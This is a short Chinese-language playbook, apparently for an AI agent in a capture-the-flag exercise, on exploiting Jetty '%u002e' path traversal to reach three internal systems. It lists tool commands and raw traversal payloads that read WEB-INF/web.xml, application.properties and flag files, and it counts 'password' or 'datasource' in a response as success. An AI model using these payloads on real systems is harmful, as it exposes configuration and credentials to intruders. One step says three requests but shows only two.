# 02 园区网关：Jetty `%u002e` 路径穿越

三个内部系统（文档中心 / 设施门户 / 供应商准入）各留一段业务记录，按顺序审。
**Spring 不把 `%u002e` 当 `..`，Jetty 会解成 `.`** —— 这是唯一的入口。

## 现成打法
```bash
python3 /workspace/agent/tools/t2_jetty.py --base <URL> --dry-run
python3 /workspace/agent/tools/t2_jetty.py --base <URL>
```
脚本会依次试：`/doc/`、`/docs/`、`/static/`、`/files/`、`/download/`、`/`，
每个前缀配三组穿越序列（`..%u002e`、汉字编码、`%2e%2e%2f`），读
`WEB-INF/web.xml`、`WEB-INF/classes/application.properties`、`../flag`、`/flag.txt`，
命中就打印响应片段。

## 手工兜底
```bash
# 1. 确认归一化层：这三个应当返回同一页（说明 %2e 被 normalize 了）
python3 tools/webreq.py GET '<URL>/a/../b'
python3 tools/webreq.py GET '<URL>/a/%2e%2e/b'

# 2. 原始字节发穿越（不要用 curl，它会重新编码）
python3 tools/raw.py --host <ip> --port <p> --path '/doc/..%u002e/..%u002e/WEB-INF/web.xml'

# 3. 汉字变体（低字节 = 想要的 ASCII）
python3 tools/raw.py --host <ip> --port <p> --path '/doc/阮严灵002e/阮严灵002e/WEB-INF/web.xml' --show-hex
```
`raw.py` 会 hexdump 前 512 字节，用来确认**发出去的字节**是 `2e 2e 25 75 30 30 32 65` 而不是 `%E9%98%AE`。

## 判据
- 成功：响应出现 `WEB-INF`、`<Context>`、`spring`、`datasource`、`password`、或业务记录字符串。
- 半成功：200 但 body 是 SPA index.html → 前缀算错，换下一个前缀。
- 失败：三种编码都 404 同一页 → 说明不是 Jetty，或需要先 `POST` 带 `X-Forwarded-Prefix`。

## 三个系统的记录
读 `WEB-INF` 之后，业务记录通常在 `/doc/records/*.json`、`/facility/records`、
`/supplier/list` 这类接口，或 `../data/*.xml`。逐个读，找到 `flag{` 就写报告。
